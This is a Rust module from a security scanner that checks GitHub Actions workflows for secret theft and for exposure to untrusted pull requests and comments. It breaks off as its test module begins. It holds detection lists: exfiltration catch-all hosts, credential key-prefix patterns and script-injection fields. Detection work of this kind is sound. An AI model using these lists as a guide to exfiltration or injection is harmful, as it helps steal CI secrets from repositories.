//! Reads GitHub workflow files for two different things:
//!
//! * **theft**: the workflow itself takes secrets and sends them away,
//!   or shows them in the log in a form that masking misses;
//! * **exposure**: the workflow is honest, but lets a stranger run code
//!   or commands where secrets or a writing token are in reach.
//!
//! The two are kept apart because the answers differ. The first means
//! somebody already got in. The second is a mistake to fix, and calling
//! it malicious would be wrong.
//!
//! Everything here is read from the file. Whether a rule set on GitHub
//! stops the same thing cannot be seen, and the findings say so.

use crate::gate::Finding;
use crate::install_chain;
use crate::scan_theft::{File, finding};
use crate::theft_signs::{Signs, look};
use crate::workflow_shell::{
    ALL, Event, Names, Place, State, expressions, is_stored, names_all_secrets, secrets_in,
};
use crate::workflow_yaml::{self as yaml, Node, Value};
use regex::{Regex, RegexSet};
use std::collections::{BTreeMap, BTreeSet};
use std::sync::LazyLock;

/// Events that a stranger can cause and that run with the repository's
/// own secrets and token.
const STRANGER_EVENTS: &[&str] = &[
    "pull_request_target",
    "issue_comment",
    "issues",
    "discussion",
    "discussion_comment",
    "workflow_run",
    "fork",
    "watch",
];

/// Services whose purpose is to receive and show whatever is sent, or
/// to hide where it goes. Useful for tests; not a place for a secret.
const CATCH_ALL_HOSTS: &[&str] = &[
    "webhook.site",
    "requestbin.net",
    "pipedream.net",
    "requestcatcher.com",
    "beeceptor.com",
    "oast.fun",
    "oast.pro",
    "oast.live",
    "oast.site",
    "oast.online",
    "oast.me",
    "interact.sh",
    "burpcollaborator.net",
    "ngrok.io",
    "ngrok-free.app",
    "ngrok.app",
    "trycloudflare.com",
    "pastebin.com",
    "transfer.sh",
];

/// Secrets whose usual name says which service they belong to:
/// (name part, words its own servers have in their name).
const SERVICES: &[(&str, &[&str])] = &[
    ("NPM", &["npm"]),
    ("PYPI", &["pypi", "python"]),
    ("CARGO", &["crates.io"]),
    ("CRATES", &["crates.io"]),
    ("RUBYGEMS", &["rubygems"]),
    ("NUGET", &["nuget"]),
    ("DOCKER", &["docker"]),
    ("AWS_", &["amazonaws", "aws"]),
    ("GCP_", &["google"]),
    ("GH_PAT", &["github"]),
    ("GH_TOKEN", &["github"]),
    ("GITHUB_PAT", &["github"]),
    ("CLOUDFLARE", &["cloudflare"]),
    ("SONAR", &["sonar"]),
    ("OPENAI", &["openai"]),
    ("ANTHROPIC", &["anthropic"]),
];

/// `.github/workflows/x.yml`, anywhere in the artifact.
pub fn is_workflow(name: &str) -> bool {
    let Some((dir, base)) = name.rsplit_once('/') else {
        return false;
    };
    (dir == ".github/workflows" || dir.ends_with("/.github/workflows"))
        && (base.ends_with(".yml") || base.ends_with(".yaml"))
}

/// The folder that holds `.github`, with a trailing `/`, or nothing.
fn repo_root(name: &str) -> &str {
    name.find(".github/workflows/").map_or("", |i| &name[..i])
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Token {
    ReadOnly,
    Writes,
    /// Not set in the file: the repository's own setting decides.
    NotSaid,
}

fn token(node: Option<&Node>) -> Option<Token> {
    let node = node?;
    Some(match &node.value {
        Value::Text(t) if t == "write-all" => Token::Writes,
        Value::Text(_) => Token::ReadOnly,
        Value::Map(m) => {
            if m.iter()
                .any(|(k, v)| v.text() == Some("write") && k != "id-token")
            {
                Token::Writes
            } else {
                Token::ReadOnly
            }
        }
        _ => Token::ReadOnly,
    })
}

fn events(on: Option<&Node>) -> Vec<String> {
    match on.map(|n| &n.value) {
        Some(Value::Text(t)) => vec![t.clone()],
        Some(Value::List(l)) => l
            .iter()
            .filter_map(|n| n.text().map(str::to_string))
            .collect(),
        Some(Value::Map(m)) => m.iter().map(|(k, _)| k.clone()).collect(),
        _ => Vec::new(),
    }
}

/// `env:` of a workflow, job or step, as names of secrets per variable.
fn read_env(node: &Node, state: &mut State) {
    for (k, v) in node.get("env").map(Node::entries).unwrap_or_default() {
        let names = state.carried_by_expression(v.text().unwrap_or_default());
        state.vars.insert(k.clone(), names);
    }
}

impl State {
    /// `${{ secrets.X }}` and `${{ env.X }}`, but not a shell's `$X`:
    /// GitHub does not expand that in `env:`.
    fn carried_by_expression(&self, text: &str) -> Names {
        let mut out = secrets_in(text);
        static ENV: LazyLock<Regex> =
            LazyLock::new(|| Regex::new(r"\benv\.([A-Za-z_]\w*)").unwrap());
        for e in expressions(text) {
            for c in ENV.captures_iter(e) {
                out.extend(self.vars.get(&c[1]).into_iter().flatten().cloned());
            }
        }
        out
    }
}

/// Text that a stranger writes and GitHub pastes into a command. The
/// list follows GitHub's own page on script injection.
fn stranger_text(expression: &str) -> Option<String> {
    static T: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(concat!(
            r"github\.event\.(?:issue|pull_request|discussion)\.(?:title|body)\b",
            r"|github\.event\.(?:comment|review|review_comment)\.body\b",
            r"|github\.event\.(?:head_commit|commits[^\s}]*)\.(?:message|author\.(?:name|email))\b",
            r"|github\.event\.workflow_run\.(?:head_branch|display_title|head_commit\.(?:message|author\.(?:name|email)))\b",
            r"|github\.event\.pull_request\.head\.(?:ref|label|repo\.(?:default_branch|description|homepage))\b",
            r"|github\.event\.changes\.(?:title|body)\.from\b",
            r"|github\.head_ref\b|(?i:tojson)\(\s*github\.event\b",
        ))
        .unwrap()
    });
    // `contains(title, 'x')` and `title == 'x'` paste yes or no.
    static YES_NO: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"^\s*!?\s*(?:contains|startsWith|endsWith|hashFiles)\s*\(").unwrap()
    });
    // `event['comment']['body']` is `event.comment.body`.
    static INDEX: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"\['([\w-]+)'\]").unwrap());
    let dotted = INDEX.replace_all(expression, ".$1");
    let found = T.find(&dotted)?;
    if YES_NO.is_match(expression)
        || expression.contains("==") && !expression.contains("||")
        || expression.contains("!=") && !expression.contains("||")
    {
        return None;
    }
    Some(found.as_str().to_string())
}

/// A condition that may keep strangers out. Whether it does is for a
/// person to say.
fn is_guard(text: &str) -> bool {
    static G: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"author_association|\blabels?\b|github\.actor|triggering_actor|sender\.login|user\.login|user\.type|full_name|\.fork\b|permission|membership|is_member|allowed|authorized").unwrap()
    });
    G.is_match(text)
}

/// The job only runs for branches of the same repository.
fn is_same_repo_only(text: &str) -> bool {
    static S: LazyLock<RegexSet> = LazyLock::new(|| {
        RegexSet::new([
            r"head\.repo\.full_name\s*==\s*(?:github\.repository|'[^']+'|github\.event\.pull_request\.base\.repo\.full_name)",
            r"github\.repository\s*==\s*github\.event\.pull_request\.head\.repo\.full_name",
            r"head_repository\.full_name\s*==\s*github\.repository",
            r"!\s*github\.event\.pull_request\.head\.repo\.fork",
            r"head\.repo\.fork\s*==\s*false",
        ])
        .unwrap()
    });
    S.is_match(text) && !text.contains("||")
}

/// Text pasted into a command, straight from a stranger or handed on.
struct Pasted {
    what: String,
    /// An earlier step or variable had it first and may have cleaned it.
    handed_on: bool,
}

/// Steps and variables of a job that were given a stranger's text.
#[derive(Default)]
struct Handed(BTreeMap<String, String>);

impl Handed {
    fn learn(&mut self, node: &Node, id: Option<&str>) {
        for (k, v) in node.get("env").map(Node::entries).unwrap_or_default() {
            if let Some(t) = self.first_in(v.text().unwrap_or_default()) {
                self.0.insert(format!("env.{k}"), t.what);
            }
        }
        if let Some(id) = id {
            let mut texts = Vec::new();
            for part in ["env", "with", "run"] {
                if let Some(n) = node.get(part) {
                    n.texts(&mut texts);
                }
            }
            if let Some(t) = texts.iter().find_map(|(t, _)| self.first_in(t)) {
                self.0.insert(format!("steps.{id}.outputs."), t.what);
            }
        }
    }

    fn first_in(&self, text: &str) -> Option<Pasted> {
        let all = expressions(text);
        if let Some(what) = all.iter().copied().find_map(stranger_text) {
            return Some(Pasted {
                what,
                handed_on: false,
            });
        }
        all.iter().find_map(|e| {
            let word = |k: &str| {
                e.find(k).is_some_and(|i| {
                    k.ends_with('.')
                        || !e[i + k.len()..]
                            .starts_with(|c: char| c == '_' || c == '-' || c.is_alphanumeric())
                })
            };
            self.0
                .iter()
                .find(|(k, _)| word(k))
                .map(|(_, what)| Pasted {
                    what: what.clone(),
                    handed_on: true,
                })
        })
    }
}

/// Does this step fetch the code of a pull request?
fn fetches_stranger_code(step: &Node) -> Option<Fetch> {
    static REF: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(concat!(
            r"github\.event\.pull_request\.(?:head\.(?:sha|ref|repo)|merge_commit_sha|number)",
            r"|github\.event\.number\b|github\.head_ref|refs/pull/",
            r"|github\.event\.workflow_run\.(?:head_(?:sha|branch|repository|commit)|pull_requests)",
            r"|github\.event\.issue\.number",
        ))
        .unwrap()
    });
    static RUN: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"\bgh\s+pr\s+checkout\b|\bgit\s+(?:fetch|pull)\b[^\n]*\b(?:refs/)?pull/|\bgit\s+(?:checkout|switch)\b[^\n]*(?:head\.(?:sha|ref)|head_ref|head_sha)").unwrap()
    });
    // `git checkout "$BRANCH"` with the branch in a variable.
    let by_variable = |run: &str| {
        run.lines()
            .filter(|l| {
                static GIT: LazyLock<Regex> = LazyLock::new(|| {
                    Regex::new(r"\bgit\s+(?:fetch|pull|checkout|switch|merge)\b").unwrap()
                });
                GIT.is_match(l)
            })
            .any(|l| {
                step.get("env")
                    .map(Node::entries)
                    .unwrap_or_default()
                    .iter()
                    .any(|(k, v)| {
                        (l.contains(&format!("${k}")) || l.contains(&format!("${{{k}")))
                            && v.text().is_some_and(|v| REF.is_match(v))
                    })
            })
    };
    if step
        .get("run")
        .and_then(Node::text)
        .is_some_and(|r| RUN.is_match(r) || by_variable(r))
    {
        return Some(Fetch {
            refused: false,
            beside: false,
            guessed: false,
        });
    }
    let uses = step.get("uses")?.text()?;
    let (action, version) = uses.split_once('@')?;
    if !action.eq_ignore_ascii_case("actions/checkout") {
        return None;
    }
    let with = step.get("with")?;
    let value = |k: &str| with.get(k).and_then(Node::text).unwrap_or_default();
    // An earlier step may have looked up the pull request's branch.
    static LOOKED_UP: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r"\b(?:steps|needs)\.[\w-]+\.outputs\.").unwrap());
    let certain = REF.is_match(value("ref")) || REF.is_match(value("repository"));
    if !certain && !LOOKED_UP.is_match(value("ref")) && !LOOKED_UP.is_match(value("repository")) {
        return None;
    }
    // Since July 2026 the major versions v2 and up refuse this unless
    // told otherwise. An exact version or commit may be older.
    static MAJOR: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"^v(?:[2-9]|[1-9]\d)$").unwrap());
    Some(Fetch {
        refused: MAJOR.is_match(version) && with.get("allow-unsafe-pr-checkout").is_none(),
        beside: with.get("path").is_some(),
        guessed: !certain,
    })
}

struct Fetch {
    refused: bool,
    beside: bool,
    guessed: bool,
}

/// Does this step start something that the fetched code controls?
fn runs_project_code(step: &Node) -> bool {
    static R: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(concat!(
            r"(?m)(?:^|[\s;&|(])(?:\./[\w.-]+|(?:npm|pnpm|yarn|bun|npx|bunx)\s+(?:ci|i|install|run|test|build|exec|t)\b|(?:yarn|pnpm|bun)\s*$|make\b|cmake\b|ninja\b|just\s|task\s",
            r"|cargo\s+(?:build|test|run|check|clippy|bench|doc|install)\b|go\s+(?:run|test|generate|build)\b",
            r"|(?:python3?|node|ruby|perl|php|deno|tsx|ts-node|bash|sh|zsh)\s+(?:-\w+\s+)*[\w./-]+\.\w+|python3?\s+-m\s+(?:build|pytest|tox|nox|pip\s+install)",
            r"|pip3?\s+install\s+(?:-e|-r|\.)|uv\s+(?:run|sync)|poetry\s+(?:install|run)|tox\b|nox\b|pytest\b",
            r"|mvn\b|\./mvnw|gradle\b|sbt\b|bundle\s+(?:install|exec)|rake\b|composer\s+install|docker\s+(?:build|compose)|dotnet\s+(?:build|test|run)|bazel(?:isk)?\s|mix\s|swift\s+(?:build|test)|pre-commit\s+run)",
        ))
        .unwrap()
    });
    step.get("uses")
        .and_then(Node::text)
        .is_some_and(|u| u.starts_with("./"))
        || step
            .get("run")
            .and_then(Node::text)
            .is_some_and(|r| R.is_match(r))
        || step
            .get("with")
            .and_then(|w| w.get("script"))
            .and_then(Node::text)
            .is_some_and(|s| {
                ["require('./", "require(\"./", "import('./", "import(\"./"]
                    .iter()
                    .any(|p| s.contains(p))
            })
}

struct Workflow<'a> {
    file: &'a str,
    files: &'a BTreeMap<&'a str, &'a [u8]>,
    out: Vec<Finding>,
}

impl Workflow<'_> {
    fn add(&mut self, kind: &str, severity: &str, line: usize, evidence: String, points: u32) {
        let place = format!("{}:{line}", self.file);
        if !self.out.iter().any(|f| f.kind == kind && f.path == place) {
            self.out
                .push(finding(kind, severity, &place, evidence, points));
        }
    }
}

fn list(names: &Names) -> String {
    if names.contains(ALL) {
        return "every secret the job can see".into();
    }
    let mut v: Vec<_> = names.iter().cloned().collect();
    let more = v.len().saturating_sub(5);
    v.truncate(5);
    let more = if more > 0 {
        format!(" and {more} more")
    } else {
        String::new()
    };
    format!("{}{more}", v.join(", "))
}

fn is_public_ip(host: &str) -> bool {
    match host.parse::<std::net::IpAddr>() {
        Ok(std::net::IpAddr::V4(a)) => !(a.is_private() || a.is_loopback() || a.is_link_local()),
        Ok(std::net::IpAddr::V6(a)) => !a.is_loopback(),
        Err(_) => false,
    }
}

/// Named secrets that belong to a known service other than `host`.
fn misplaced(names: &Names, host: &str) -> BTreeSet<&'static str> {
    names
        .iter()
        .filter_map(|n| SERVICES.iter().find(|(part, _)| n.contains(part)))
        .filter(|(_, own)| !own.iter().any(|w| host.contains(w)))
        .map(|(part, _)| *part)
        .collect()
}

fn judge_sent(w: &mut Workflow<'_>, line: usize, names: &Names, whole_env: bool, to: &Place) {
    let stored: Names = names.iter().filter(|n| is_stored(n)).cloned().collect();
    let (place, host) = match to {
        Place::Host(h) => (h.clone(), h.as_str()),
        Place::Unknown => ("an address the file doesn't show".to_string(), ""),
    };
    let what = if whole_env && !stored.contains(ALL) {
        if stored.is_empty() {
            "the whole environment".to_string()
        } else {
            format!("the whole environment, with {}", list(&stored))
        }
    } else {
        list(&stored)
    };
    let theft = "theft_workflow_secrets_sent";
    let catch_all = CATCH_ALL_HOSTS
        .iter()
        .any(|h| host == *h || host.ends_with(&format!(".{h}")));
    let elsewhere = misplaced(&stored, host);
    if stored.contains(ALL) || whole_env && !stored.is_empty() {
        w.add(
            theft,
            "critical",
            line,
            format!("sends {what} to {place}"),
            75,
        );
    } else if stored.is_empty() && !whole_env {
        // Only the job's own token, in the data instead of a header.
        if catch_all || is_public_ip(host) {
            w.add(
                theft,
                "critical",
                line,
                format!("sends the job's own GitHub token to {place}"),
                75,
            );
        }
    } else if catch_all {
        w.add(
            theft,
            "critical",
            line,
            format!("sends {what} to {place}, a service that takes and shows anything it is sent"),
            75,
        );
    } else if is_public_ip(host) && stored.len() >= 2 {
        w.add(
            theft,
            "critical",
            line,
            format!("sends {what} to a bare address ({place})"),
            75,
        );
    } else if elsewhere.len() >= 2 {
        w.add(
            theft,
            "critical",
            line,
            format!("sends {what} to {place}, which is none of the services they belong to"),
            75,
        );
    } else if elsewhere.len() == 1 || is_public_ip(host) || whole_env {
        w.add(
            "possible_workflow_theft",
            "high",
            line,
            format!("sends {what} in the data of a request to {place}. It may have a good reason; bhote can't tell"),
            40,
        );
    }
}

fn judge_script(w: &mut Workflow<'_>, script: &str, first: usize, state: &mut State) {
    for (at, e) in state.run(script) {
        let line = first + at;
        match e {
            Event::Sent { names, whole_env, to } => judge_sent(w, line, &names, whole_env, &to),
            Event::PrintedDisguised { names } if names.contains(ALL) || names.len() >= 2 => w.add(
                "theft_workflow_secrets_in_log",
                "critical",
                line,
                format!("prints {} to the log in changed form, which GitHub's masking misses", list(&names)),
                75,
            ),
            Event::PrintedDisguised { names } => w.add(
                "possible_workflow_theft",
                "high",
                line,
                format!("prints {} to the log in changed form, which GitHub's masking misses", list(&names)),
                40,
            ),
            Event::PrintedAll => w.add(
                "possible_workflow_theft",
                "high",
                line,
                "prints every secret to the log. GitHub masks values it knows, but not every form of them".into(),
                40,
            ),
        }
    }
}

fn judge_signs(w: &mut Workflow<'_>, s: &Signs, script: &str, line: usize, has_secrets: bool) {
    static HISTORY: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r"\bgit\s+log\b[^\n]*(?:-p\b|--patch)").unwrap());
    static KEY_SHAPES: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(
            r"AKIA|ASIA|gh[pousr]_|github_pat_|xox[bp]|AIza|sk-ant|glpat-|BEGIN [A-Z ]*PRIVATE KEY",
        )
        .unwrap()
    });
    if s.runner_memory {
        w.add(
            "theft_workflow_runner_memory",
            "critical",
            line,
            "reads the memory of the program that runs the job, where all its secrets are".into(),
            90,
        );
    }
    if HISTORY.is_match(script) && KEY_SHAPES.is_match(script) && s.sends {
        w.add(
            "theft_workflow_history",
            "critical",
            line,
            "searches the repository's whole history for keys and sends data out".into(),
            75,
        );
    }
    // Written in the step itself, or in a script it starts: real
    // projects have scripts that read the environment and call a service.
    let written_here = look(script);
    if s.leaves() && s.sources() >= 3 || written_here.sends && written_here.whole_env && has_secrets
    {
        w.add(
            "theft_workflow_logins",
            "critical",
            line,
            format!("collects {}, and sends data out", s.collected()),
            75,
        );
    } else if s.sends && s.whole_env && has_secrets {
        w.add("unclear_workflow_code", "medium", line, "starts a script that reads the whole environment, secrets included, and sends data out; bhote can't tell what it sends".into(), 10);
    }
    if s.hidden {
        w.add(
            "unclear_workflow_code",
            "high",
            line,
            "runs code that is scrambled or unpacked on the spot, so bhote can't tell what it does"
                .into(),
            30,
        );
    }
}

fn check_one(w: &mut Workflow<'_>, doc: &Node) {
    let on = events(doc.get("on"));
    let strangers: Vec<&str> = STRANGER_EVENTS
        .iter()
        .copied()
        .filter(|e| on.iter().any(|o| o == e))
        .collect();
    let top_token = token(doc.get("permissions"));
    let mut top = State::default();
    read_env(doc, &mut top);
    if doc.get("jobs").is_some_and(|j| j.value == Value::Empty) {
        return; // every job is commented out: nothing runs
    }
    let Some(jobs) = doc.get("jobs").map(Node::entries).filter(|j| !j.is_empty()) else {
        w.add(
            "unclear_workflow",
            "medium",
            1,
            "has no jobs that bhote can read, so bhote can't tell what it does".into(),
            30,
        );
        return;
    };
    if doc.get("permissions").and_then(Node::text) == Some("write-all") {
        let line = doc.get("permissions").map_or(1, |n| n.line);
        w.add(
            "note_workflow_wide_token",
            "medium",
            line,
            "gives every job a token that can change anything in the repository".into(),
            0,
        );
    }
    let mut unpinned: BTreeSet<String> = BTreeSet::new();
    let mut pin_line = 0;
    for (_, job) in jobs {
        let mut state = top.clone();
        read_env(job, &mut state);
        let job_token = token(job.get("permissions"))
            .or(top_token)
            .unwrap_or(Token::NotSaid);
        if job.get("permissions").and_then(Node::text) == Some("write-all") {
            w.add(
                "note_workflow_wide_token",
                "medium",
                job.line,
                "gives this job a token that can change anything in the repository".into(),
                0,
            );
        }
        let mut texts = Vec::new();
        job.texts(&mut texts);
        let mut secrets: Names = texts
            .iter()
            .flat_map(|(t, _)| secrets_in(t))
            .chain(top.vars.values().flatten().cloned())
            .collect();
        if job.get("secrets").and_then(Node::text) == Some("inherit") {
            secrets.insert(ALL.into());
        }
        let stored: Names = secrets.iter().filter(|n| is_stored(n)).cloned().collect();

        // A stored publishing token next to a way that needs none.
        let short_lived = [job.get("permissions"), doc.get("permissions")]
            .into_iter()
            .flatten()
            .next()
            .and_then(|p| p.get("id-token"))
            .and_then(Node::text)
            == Some("write");
        if short_lived {
            for (t, line) in &texts {
                if let Some(n) = secrets_in(t).iter().find(|n| {
                    [
                        "CARGO_REGISTRY",
                        "CRATES",
                        "NPM_TOKEN",
                        "NPM_AUTH",
                        "PYPI",
                        "RUBYGEMS",
                    ]
                    .iter()
                    .any(|p| n.contains(p))
                }) {
                    w.add("note_workflow_stored_publish_token", "medium", *line, format!("can publish with a short-lived token, yet also keeps {n} as a stored secret, which stays useful to a thief"), 0);
                }
            }
        }

        let job_if = job.get("if").and_then(Node::text).unwrap_or_default();
        let needs: Vec<&str> = match job.get("needs").map(|n| &n.value) {
            Some(Value::Text(t)) => vec![t],
            Some(Value::List(l)) => l.iter().filter_map(Node::text).collect(),
            _ => Vec::new(),
        };
        let guarded_before = needs.iter().any(|n| {
            jobs.iter().find(|(k, _)| k == n).is_some_and(|(k, j)| {
                let mut t = Vec::new();
                j.texts(&mut t);
                j.get("environment").is_some() || is_guard(k) || t.iter().any(|(t, _)| is_guard(t))
            })
        });
        let mut guarded = is_guard(job_if) || job.get("environment").is_some() || guarded_before;
        let same_repo = is_same_repo_only(job_if);
        let own_machine = job.get("runs-on").is_some_and(|r| {
            let mut t = Vec::new();
            r.texts(&mut t);
            t.iter().any(|(t, _)| t.contains("self-hosted"))
        });
        let reach = match (stored.is_empty(), job_token) {
            (false, _) => format!("stored secrets ({})", list(&stored)),
            (true, Token::Writes) => "a token that can change the repository".into(),
            _ => String::new(),
        };

        if let Some(u) = job.get("uses") {
            note_unpinned(u, &mut unpinned, &mut pin_line);
        }
        if let Some(c) = job
            .get("container")
            .and_then(|c| c.text().or_else(|| c.get("image").and_then(Node::text)))
        {
            let _ = c; // Images are pinned by digest; not judged yet.
        }

        let mut handed = Handed::default();
        handed.learn(doc, None);
        handed.learn(job, None);
        let mut fetched: Option<(Fetch, usize)> = None;
        let root = repo_root(w.file).trim_end_matches('/').to_string();
        for step in job.get("steps").map(Node::items).unwrap_or_default() {
            let mut here = state.clone();
            read_env(step, &mut here);
            let step_if = step.get("if").and_then(Node::text).unwrap_or_default();
            // A step that looks up who is asking, before anything else.
            guarded |= ["uses", "name", "id"]
                .iter()
                .any(|k| step.get(k).and_then(Node::text).is_some_and(is_guard));
            handed.learn(step, None);
            let run = step.get("run");
            let js = step.get("with").and_then(|x| x.get("script"));
            for (node, shell) in [(run, true), (js, false)] {
                let Some((node, script)) = node.and_then(|n| Some((n, n.text()?))) else {
                    continue;
                };
                if shell {
                    judge_script(w, script, node.line, &mut here);
                }
                let in_reach = here.vars.values().flatten().any(|n| is_stored(n))
                    || secrets_in(script).iter().any(|n| is_stored(n));
                // Scripts of the repository that the step starts.
                let signs = if shell {
                    install_chain::signs_of(script, &root, w.files)
                } else {
                    look(script)
                };
                judge_signs(w, &signs, script, node.line, in_reach);
                // No normal use needs every secret and a way out in the
                // same step, whatever language the step is written in.
                let every = secrets_in(script).contains(ALL)
                    || here
                        .vars
                        .iter()
                        .any(|(k, n)| n.contains(ALL) && script.contains(k.as_str()));
                let lines = node.line..=node.line + script.matches('\n').count();
                let told = w.out.iter().any(|f| {
                    f.kind.starts_with("theft_")
                        && f.path
                            .rsplit_once(':')
                            .and_then(|(_, l)| l.parse().ok())
                            .is_some_and(|l| lines.contains(&l))
                });
                if every && signs.sends && !told {
                    w.add(
                        "theft_workflow_secrets_sent",
                        "critical",
                        node.line,
                        "takes every secret of the repository and sends data out in the same step"
                            .into(),
                        75,
                    );
                }
                if shell && signs.runs_fetched && in_reach {
                    w.add("note_workflow_fetched_script", "low", node.line, "downloads a script and runs it with secrets in reach; bhote can't see that script".into(), 0);
                }

                if let Some(t) = handed.first_in(script) {
                    let line = node.line
                        + script[..script.find(&t.what).unwrap_or(0)]
                            .matches('\n')
                            .count();
                    judge_pasted(
                        w,
                        line,
                        &t,
                        &Setting {
                            strangers: &strangers,
                            reach: &reach,
                            token: job_token,
                            own_machine,
                            guarded: guarded || is_guard(step_if),
                            same_repo,
                        },
                    );
                }
            }
            handed.learn(step, step.get("id").and_then(Node::text));
            // Later steps see files, not this step's variables.
            state.files = here.files;

            if let Some(u) = step.get("uses") {
                note_unpinned(u, &mut unpinned, &mut pin_line);
                let name = u.text().unwrap_or_default();
                if name
                    .to_ascii_lowercase()
                    .starts_with("actions/upload-artifact@")
                    && let Some(path) = step
                        .get("with")
                        .and_then(|x| x.get("path"))
                        .and_then(Node::text)
                {
                    let names: Names = path
                        .split_whitespace()
                        .filter_map(|p| {
                            let p = p.trim_start_matches("./");
                            state.files.iter().find(|(f, _)| {
                                *f == p
                                    || p.ends_with(&format!("/{f}"))
                                    || f.starts_with(&format!("{}/", p.trim_end_matches('/')))
                            })
                        })
                        .flat_map(|(_, n)| n.iter().filter(|n| is_stored(n)).cloned())
                        .collect();
                    if names.contains(ALL) || names.len() >= 3 {
                        w.add(
                            "theft_workflow_secrets_sent",
                            "critical",
                            u.line,
                            format!(
                                "saves {} as a file that can be downloaded from the run",
                                list(&names)
                            ),
                            75,
                        );
                    }
                }
            }
            let mut t = Vec::new();
            step.texts(&mut t);
            if let Some((_, line)) = t
                .iter()
                .find(|(t, _)| expressions(t).into_iter().any(names_all_secrets))
            {
                w.add("exposure_workflow_all_secrets", "medium", *line, "hands every secret of the repository to one step; naming the ones it needs limits what can leak".into(), 10);
            }

            if fetched
                .as_ref()
                .is_none_or(|(f, _)| f.refused || f.beside || f.guessed)
                && let Some(f) = fetches_stranger_code(step)
            {
                fetched = Some((f, step.line));
            } else if let Some((f, line)) = &fetched
                && runs_project_code(step)
                && ["pull_request_target", "issue_comment", "workflow_run"]
                    .iter()
                    .any(|e| strangers.contains(e))
                && !same_repo
            {
                let when = strangers.join(", ");
                let base = format!("on {when}, fetches a stranger's code and then runs it");
                if reach.is_empty() && job_token == Token::ReadOnly {
                    continue;
                }
                let (points, severity, tail) = if reach.is_empty() {
                    (10, "medium", " with a token whose rights the file doesn't say, so bhote can't tell how bad that is".to_string())
                } else if f.guessed {
                    if guarded || is_guard(step_if) {
                        continue;
                    }
                    (
                        10,
                        "medium",
                        format!(
                            " with {reach} in reach. An earlier step picks the branch, so bhote can't tell whose code it is"
                        ),
                    )
                } else if f.refused {
                    (
                        10,
                        "medium",
                        format!(
                            " with {reach} in reach. Current versions of the checkout action refuse this by default; relying on that is fragile"
                        ),
                    )
                } else if guarded || is_guard(step_if) {
                    (
                        10,
                        "medium",
                        format!(
                            " with {reach} in reach. A condition or approval may keep strangers out; bhote can't tell"
                        ),
                    )
                } else if f.beside {
                    (
                        10,
                        "medium",
                        format!(
                            " with {reach} in reach. The code sits in its own folder, so bhote can't tell whether it is really run"
                        ),
                    )
                } else {
                    (30, "high", format!(" with {reach} in reach"))
                };
                w.add(
                    "exposure_workflow_stranger_code",
                    severity,
                    *line,
                    format!("{base}{tail}"),
                    points,
                );
            }
        }
    }
    if !unpinned.is_empty() {
        let mut v: Vec<_> = unpinned.iter().cloned().collect();
        let n = v.len();
        v.truncate(4);
        let more = if n > 4 {
            format!(" and {} more", n - 4)
        } else {
            String::new()
        };
        w.add(
            "note_workflow_moving_actions",
            "low",
            pin_line,
            format!(
                "uses {n} action{} by a name that can be moved to other code later: {}{more}",
                if n == 1 { "" } else { "s" },
                v.join(", ")
            ),
            0,
        );
    }
}

struct Setting<'a> {
    strangers: &'a [&'a str],
    reach: &'a str,
    token: Token,
    own_machine: bool,
    guarded: bool,
    same_repo: bool,
}

fn judge_pasted(w: &mut Workflow<'_>, line: usize, pasted: &Pasted, s: &Setting<'_>) {
    let what = if pasted.handed_on {
        format!("{} (after another step handled it)", pasted.what)
    } else {
        pasted.what.clone()
    };
    let kind = "exposure_workflow_stranger_text";
    if s.strangers.is_empty() || s.same_repo {
        // On a plain pull request there are no secrets to take.
        w.add("note_workflow_pasted_text", "low", line, format!("pastes {what} into a command; whoever writes it can add commands. No secrets are in reach for strangers here"), 0);
        return;
    }
    let base = format!(
        "on {}, pastes {what} into a command, so whoever writes it can run commands",
        s.strangers.join(", ")
    );
    if s.guarded {
        w.add(
            kind,
            "medium",
            line,
            format!("{base}. A condition or approval may keep strangers out; bhote can't tell"),
            10,
        );
    } else if pasted.handed_on {
        w.add(
            kind,
            "medium",
            line,
            format!("{base}, unless that step cleaned it; bhote can't tell"),
            10,
        );
    } else if s.own_machine {
        w.add(
            kind,
            "critical",
            line,
            format!("{base} on the owner's own machine"),
            40,
        );
    } else if !s.reach.is_empty() {
        w.add(
            kind,
            "high",
            line,
            format!("{base} with {} in reach", s.reach),
            30,
        );
    } else if s.token == Token::NotSaid {
        w.add(kind, "medium", line, format!("{base} with a token whose rights the file doesn't say, so bhote can't tell how bad that is"), 10);
    } else {
        w.add(
            "note_workflow_pasted_text",
            "low",
            line,
            format!("{base}, but with no secrets and a token that can only read"),
            0,
        );
    }
}

fn note_unpinned(uses: &Node, out: &mut BTreeSet<String>, line: &mut usize) {
    let Some(u) = uses.text() else { return };
    if u.starts_with("./") || u.starts_with("docker://") && u.contains("@sha256:") {
        return;
    }
    let version = u.rsplit_once('@').map_or("", |(_, v)| v);
    if version.len() == 40 && version.bytes().all(|b| b.is_ascii_hexdigit()) {
        return;
    }
    if out.is_empty() {
        *line = uses.line;
    }
    out.insert(u.to_string());
}

pub fn check(files: &[File<'_>]) -> Vec<Finding> {
    let map: BTreeMap<&str, &[u8]> = files.iter().map(|f| (f.name, f.bytes)).collect();
    let mut out = Vec::new();
    for f in files.iter().filter(|f| is_workflow(f.name)) {
        let mut w = Workflow {
            file: f.name,
            files: &map,
            out: Vec::new(),
        };
        match std::str::from_utf8(f.bytes) {
            Err(_) => w.add(
                "unclear_workflow",
                "medium",
                1,
                "is not text, so bhote can't tell what it does".into(),
                30,
            ),
            Ok(text) => match yaml::read(text) {
                Ok(doc) => check_one(&mut w, &doc),
                Err(e) => w.add(
                    "unclear_workflow",
                    "medium",
                    e.line,
                    format!(
                        "could not be read ({}), so bhote can't tell what it does",
                        e.why
                    ),
                    30,
                ),
            },
        }
        out.append(&mut w.out);
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::scan_theft::tests::{kinds, scan};

    fn wf(on: &str, extra: &str, steps: &str) -> Vec<Finding> {
        let steps: String = steps.lines().map(|l| format!("      {l}\n")).collect();
        let text = format!(
